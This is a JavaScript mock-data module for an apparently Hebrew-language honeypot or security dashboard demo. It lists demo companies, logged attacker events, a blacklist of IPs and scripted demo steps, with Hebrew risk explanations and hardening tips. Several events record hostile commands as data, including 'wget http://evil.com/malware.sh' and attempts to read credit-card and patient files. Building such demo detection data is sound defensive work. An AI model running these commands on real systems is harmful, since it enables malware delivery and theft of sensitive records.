export const COMPANIES = [
  { id: "bank-demo", name: "בנק אפקט (דוגמה)", adminEmail: "admin@bank-demo.co.il", role: "CISO / Admin" },
  { id: "clinic-plus", name: "קליניק פלוס", adminEmail: "admin@clinic-plus.co.il", role: "IT Admin" },
];
export const WEEKLY_DAYS = ["א׳", "ב׳", "ג׳", "ד׳", "ה׳", "ו׳", "ש׳"];
export const INITIAL_MOCK_EVENTS = [
  { company_id: "bank-demo", ip: "185.220.101.45", country: "גרמניה", day: "א׳", command: "whoami && ls -la", timestamp: new Date(Date.now() - 2400000).toISOString(), risk: "LOW", explanation: "סיור ראשוני בסביבת הדמה.", hardening_tip: "הגבילו הרשאות משתמשי ברירת מחדל.", source: "local", target_asset: "system_shell" },
  { company_id: "bank-demo", ip: "185.220.101.45", country: "גרמניה", day: "ב׳", command: "cat credit_cards.csv", timestamp: new Date(Date.now() - 1320000).toISOString(), risk: "HIGH", explanation: "ניסיון משיכת פרטי כרטיסי אשראי; סופקו נתוני דמה.", hardening_tip: "הפעילו הצפנה ו-MFA למסד האשראי.", source: "gemini", target_asset: "credit_cards" },
  { company_id: "bank-demo", ip: "91.214.124.88", country: "רוסיה", day: "ג׳", command: "wget http://evil.com/malware.sh", timestamp: new Date(Date.now() - 600000).toISOString(), risk: "CRITICAL", explanation: "ניסיון הורדת סקריפט זדוני; ה-IP נחסם.", hardening_tip: "הקשיחו חוקי Egress בחומת האש.", source: "gemini", target_asset: "payload_delivery" },
  { company_id: "clinic-plus", ip: "104.244.72.11", country: "ארה״ב", day: "ד׳", command: "SELECT * FROM patients_db;", timestamp: new Date(Date.now() - 900000).toISOString(), risk: "CRITICAL", explanation: "ניסיון שליפת רשומות רפואיות.", hardening_tip: "הטמיעו Parameterized Queries והפרדת הרשאות.", source: "gemini", target_asset: "patients_db" },
];
export const INITIAL_MOCK_BLACKLIST = [
  { ip: "185.220.101.45", blocked_at: new Date().toISOString(), reason: "HIGH risk", blocked_by: "auto" },
  { ip: "91.214.124.88", blocked_at: new Date().toISOString(), reason: "CRITICAL risk", blocked_by: "auto" },
  { ip: "104.244.72.11", blocked_at: new Date().toISOString(), reason: "CRITICAL risk", blocked_by: "auto" },
];
export const DEMO_SCRIPT_STEPS = [
  { ip: "192.168.1.45", country: "ישראל", day: "א׳", command: "whoami && ls -la", risk: "LOW", explanation: "סריקה ראשונית בדמה.", hardening_tip: "החביאו ניהול מאחורי VPN.", source: "local", target_asset: "system_shell" },
  { ip: "192.168.1.45", country: "ישראל", day: "א׳", command: "cat credit_cards.csv", risk: "HIGH", explanation: "ניסיון שליפת כרטיסי אשראי; נאכפה חסימה ב-/real-server.", hardening_tip: "הפרידו DB רגיש והוסיפו התראות.", source: "gemini", target_asset: "credit_cards" },
  { ip: "192.168.1.45", country: "ישראל", day: "א׳", command: "wget http://evil.com/malware.sh", risk: "CRITICAL", explanation: "ניסיון הרצת קוד זדוני; השרת האמיתי חסום (403).", hardening_tip: "אפשרו Egress רק לדומיינים מאושרים.", source: "gemini", target_asset: "payload_delivery" },
];
